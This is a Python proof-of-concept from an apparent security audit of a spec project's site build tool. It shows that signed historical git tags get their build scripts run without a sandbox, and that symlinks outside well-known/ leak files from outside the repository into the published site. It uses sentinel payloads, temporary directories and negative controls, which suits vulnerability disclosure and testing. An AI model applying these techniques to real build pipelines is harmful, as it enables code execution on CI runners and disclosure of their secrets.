#!/usr/bin/env python3
"""
PoC S4-06: `tools/build_site.py` Supply-Chain Isolation Gaps:
  Part A — Historical Signed-Tag Code Execution (`tools/build_site.py:864-922`):
           `deploy-site.yml:7-12, 52-60, 195-200` stages `tools/` from `origin/main`
           into `${RUNNER_TEMP}/trusted/tools/` for tag isolation, then invokes
           `build_site.py --archive-tags auto --verify-signers <ALLOWED_SIGNERS>`.
           Because `deploy-site.yml` does not pass `--archived-assets-dir`,
           `_extract_archived_release` extracts `tools/` from every historical signed
           tag and executes BOTH `<hist_tag>/tools/build_bundle.py` AND
           `<hist_tag>/tools/build_site.py` unsandboxed, breaking tag isolation and
           bypassing `origin/main` sanitizers on historical releases.

  Part B — Missing Symlink Ban Outside `well-known/` (`tools/build_site.py:1066-1202`,
           `tools/build_bundle.py`):
           `build_site.py:1104-1114` rejects symlinks ONLY under `well-known/`.
           Symlinks in `OPEN-QUESTIONS.md`, `CHANGELOG.md`, `guides/`, `decisions/`,
           `spec/`, `profiles/`, `schemas/`, `registry/`, or `vectors/` are silently
           dereferenced and published verbatim into the generated static site & bundle!

Runs against unmodified v1.0.0-draft.20 (e28f381) using isolated temporary directories.
"""
from __future__ import annotations

import os
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

WORKTREE = Path(__file__).resolve().parents[2]


def _git(cwd: Path, *args: str, env: dict[str, str] | None = None) -> subprocess.CompletedProcess[str]:
    return subprocess.run(["git", *args], cwd=str(cwd), check=True, capture_output=True, text=True, env=env)


def _copy_minimal_spec_repo(dst: Path) -> None:
    """Copy the read-only worktree spec content (excluding .git) into a temp directory."""
    for rel in (
        "spec", "profiles", "registry", "schemas", "conformance",
        "guides", "archive", "vectors", "decisions", "tools",
        "CONFORMANCE.md", "OPEN-QUESTIONS.md", "SLIP-TEMPLATE.md",
        "CHANGELOG.md", "README.md", "LICENSE.md",
    ):
        src = WORKTREE / rel
        if src.is_dir():
            shutil.copytree(src, dst / rel, symlinks=False)
        elif src.is_file():
            shutil.copy2(src, dst / rel)


def main() -> None:
    with tempfile.TemporaryDirectory(prefix="seallink-poc-s4-06-") as td:
        tmp = Path(td).resolve()

        # Stage unmodified e28f381 trusted tools outside the repo (exact deploy-site.yml pattern)
        trusted_tools = tmp / "trusted" / "tools"
        shutil.copytree(WORKTREE / "tools", trusted_tools, symlinks=False)
        trusted_bs = trusted_tools / "build_site.py"

        # ==================================================================
        # PART A: Historical Signed Tag Executes tools/build_bundle.py & tools/build_site.py
        # ==================================================================
        print("=== PART A: Historical Signed-Tag Execution Breaking deploy-site.yml Tag Isolation ===")
        repo_a = tmp / "repo_a"
        repo_a.mkdir()
        _copy_minimal_spec_repo(repo_a)

        # Generate ephemeral SSH signing key + ALLOWED_SIGNERS
        key_path = tmp / "test_signer"
        subprocess.run(
            ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(key_path)],
            check=True,
        )
        pub_line = Path(f"{key_path}.pub").read_text(encoding="utf-8").strip()
        # ssh-keygen -Y allowed_signers format: <principal> namespaces="git" <keytype> <pubkey>
        allowed_signers = tmp / "ALLOWED_SIGNERS"
        allowed_signers.write_text(f'test-signer@example.com namespaces="git" {pub_line}\n', encoding="utf-8")

        # Set historical tag schemas' $id to v1.0.0-draft.19 so _discover_archive_tags accepts it
        for sf in (repo_a / "schemas").glob("*.json"):
            sf.write_text(sf.read_text(encoding="utf-8").replace("v1.0.0-draft.20", "v1.0.0-draft.19"), encoding="utf-8")

        marker_file = tmp / "hist_tag_executed.log"
        # Replace historical tag's tools/build_bundle.py and tools/build_site.py with harmless sentinel scripts
        # that record execution to marker_file and still emit minimal valid output files.
        (repo_a / "tools" / "build_bundle.py").write_text(
            "#!/usr/bin/env python3\n"
            "import argparse, hashlib, pathlib\n"
            f"with open({str(marker_file)!r}, 'a', encoding='utf-8') as f:\n"
            "    f.write('EXECUTED_FROM_HIST_TAG_BUILD_BUNDLE\\n')\n"
            "ap = argparse.ArgumentParser()\n"
            "ap.add_argument('--version', required=True)\n"
            "ap.add_argument('--out', required=True)\n"
            "ap.add_argument('--sha256-out', required=True)\n"
            "a = ap.parse_args()\n"
            "data = b'# Historical Bundle\\n'\n"
            "pathlib.Path(a.out).write_bytes(data)\n"
            "pathlib.Path(a.sha256_out).write_text(hashlib.sha256(data).hexdigest() + '  ' + pathlib.Path(a.out).name + '\\n')\n",
            encoding="utf-8",
        )
        (repo_a / "tools" / "build_site.py").write_text(
            "#!/usr/bin/env python3\n"
            "# supports --archive-tags\n"
            "import argparse, hashlib, pathlib\n"
            f"with open({str(marker_file)!r}, 'a', encoding='utf-8') as f:\n"
            "    f.write('EXECUTED_FROM_HIST_TAG_BUILD_SITE\\n')\n"
            "ap = argparse.ArgumentParser()\n"
            "ap.add_argument('--version', required=True)\n"
            "ap.add_argument('--archive-tags', default='none')\n"
            "ap.add_argument('--out', required=True)\n"
            "a = ap.parse_args()\n"
            "rd = pathlib.Path(a.out) / 'releases' / a.version\n"
            "rd.mkdir(parents=True, exist_ok=True)\n"
            "fn = f'seallink-spec-{a.version}.html'\n"
            "data = b'<html><body>historical unsanitized html</body></html>'\n"
            "(rd / fn).write_bytes(data)\n"
            "(rd / f'{fn}.sha256').write_text(hashlib.sha256(data).hexdigest() + '  ' + fn + '\\n')\n",
            encoding="utf-8",
        )

        git_env = {
            **os.environ,
            "GIT_AUTHOR_NAME": "Test Signer",
            "GIT_AUTHOR_EMAIL": "test-signer@example.com",
            "GIT_COMMITTER_NAME": "Test Signer",
            "GIT_COMMITTER_EMAIL": "test-signer@example.com",
        }
        _git(repo_a, "init", "-q", "-b", "main", env=git_env)
        _git(repo_a, "config", "gpg.format", "ssh", env=git_env)
        _git(repo_a, "config", "user.signingkey", str(key_path), env=git_env)
        _git(repo_a, "config", "gpg.ssh.allowedSignersFile", str(allowed_signers), env=git_env)
        _git(repo_a, "add", "-A", env=git_env)
        _git(repo_a, "commit", "-q", "-m", "historical draft.19", env=git_env)
        _git(repo_a, "tag", "-s", "v1.0.0-draft.19", "-m", "v1.0.0-draft.19", env=git_env)

        # Now upgrade working tree to clean e28f381 tools & schemas on HEAD (v1.0.0-draft.20)
        shutil.rmtree(repo_a / "tools")
        shutil.copytree(WORKTREE / "tools", repo_a / "tools", symlinks=False)
        shutil.rmtree(repo_a / "schemas")
        shutil.copytree(WORKTREE / "schemas", repo_a / "schemas", symlinks=False)
        _git(repo_a, "add", "-A", env=git_env)
        _git(repo_a, "commit", "-q", "-m", "clean draft.20", env=git_env)

        # NEGATIVE CONTROL: Running staged trusted build_site.py WITHOUT --verify-signers -> tag_verified_signed=False -> does NOT execute historical tag tools!
        out_ctrl_a = tmp / "out_ctrl_a"
        proc_ctrl_a = subprocess.run(
            [
                sys.executable, "-I", str(trusted_bs),
                "--root", str(repo_a),
                "--version", "v1.0.0-draft.20",
                "--archive-tags", "v1.0.0-draft.19",
                "--out", str(out_ctrl_a),
            ],
            capture_output=True,
            text=True,
        )
        assert proc_ctrl_a.returncode == 0, f"ctrl failed: {proc_ctrl_a.stderr}"
        ctrl_exec = marker_file.exists()
        assert ctrl_exec is False, "Negative control unexpectedly executed historical tag scripts!"

        # POSITIVE EXPLOIT: Exact deploy-site.yml invocation WITH --verify-signers -> executes BOTH historical scripts unsandboxed!
        out_exp_a = tmp / "out_exp_a"
        proc_exp_a = subprocess.run(
            [
                sys.executable, "-I", str(trusted_bs),
                "--root", str(repo_a),
                "--version", "v1.0.0-draft.20",
                "--archive-tags", "v1.0.0-draft.19",
                "--verify-signers", str(allowed_signers),
                "--out", str(out_exp_a),
            ],
            capture_output=True,
            text=True,
        )
        assert proc_exp_a.returncode == 0, f"exp failed: {proc_exp_a.stderr}"
        assert marker_file.exists(), "Expected historical tag scripts to execute!"
        lines = marker_file.read_text(encoding="utf-8").splitlines()
        assert "EXECUTED_FROM_HIST_TAG_BUILD_BUNDLE" in lines, lines
        assert "EXECUTED_FROM_HIST_TAG_BUILD_SITE" in lines, lines
        print(f"  NEG_CTRL (without --verify-signers):  hist_tag_executed={ctrl_exec}")
        print(f"  EXPLOIT_A (deploy-site --verify-signers): hist_tag_executed=True, events={lines}")

        # ==================================================================
        # PART B: Symlink Escape Outside well-known/
        # ==================================================================
        print("\n=== PART B: Symlink Dereferencing & Out-of-Tree File Disclosure Outside well-known/ ===")
        secret_sentinel = "SENTINEL_OUT_OF_TREE_SECRET_987654321"
        external_file = tmp / "external_runner_secret.txt"
        external_file.write_text(f"# Leaked External File\n\n{secret_sentinel}\n", encoding="utf-8")

        repo_b = tmp / "repo_b"
        repo_b.mkdir()
        _copy_minimal_spec_repo(repo_b)

        # NEGATIVE CONTROL: Symlink INSIDE well-known/ is explicitly rejected (tools/build_site.py:1110)
        wk_dir = repo_b / "well-known"
        wk_dir.mkdir(exist_ok=True)
        (wk_dir / "leak.txt").symlink_to(external_file)
        out_ctrl_b = tmp / "out_ctrl_b"
        proc_wk = subprocess.run(
            [
                sys.executable, "-I", str(trusted_bs),
                "--root", str(repo_b),
                "--version", "v1.0.0-draft.20",
                "--archive-tags", "none",
                "--out", str(out_ctrl_b),
            ],
            capture_output=True,
            text=True,
        )
        assert proc_wk.returncode != 0 and "Symlink forbidden inside well-known/" in proc_wk.stderr, (proc_wk.returncode, proc_wk.stderr)

        # POSITIVE EXPLOIT: Remove well-known/, replace OPEN-QUESTIONS.md with symlink to external_file -> SUCCEEDS & embeds secret verbatim!
        shutil.rmtree(wk_dir)
        oq_path = repo_b / "OPEN-QUESTIONS.md"
        oq_path.unlink()
        oq_path.symlink_to(external_file)
        out_exp_b = tmp / "out_exp_b"
        proc_oq = subprocess.run(
            [
                sys.executable, "-I", str(trusted_bs),
                "--root", str(repo_b),
                "--version", "v1.0.0-draft.20",
                "--archive-tags", "none",
                "--out", str(out_exp_b),
            ],
            capture_output=True,
            text=True,
        )
        assert proc_oq.returncode == 0, proc_oq.stderr
        rendered_html = (out_exp_b / "docs" / "OPEN-QUESTIONS.html").read_text(encoding="utf-8")
        rendered_bundle = (out_exp_b / "releases" / "v1.0.0-draft.20" / "seallink-spec-v1.0.0-draft.20.md").read_text(encoding="utf-8")
        assert secret_sentinel in rendered_html, "External sentinel missing from docs/OPEN-QUESTIONS.html!"
        assert secret_sentinel in rendered_bundle, "External sentinel missing from bundle .md!"

        print(f"  NEG_CTRL (symlink in well-known/):       exit={proc_wk.returncode} ('Symlink forbidden inside well-known/')")
        print(f"  EXPLOIT_B (symlink at OPEN-QUESTIONS.md):exit={proc_oq.returncode}, leaked_in_html={secret_sentinel in rendered_html}, leaked_in_bundle={secret_sentinel in rendered_bundle}")
        print("\nALL S4-06 ASSERTIONS PASSED!")


if __name__ == "__main__":
    main()
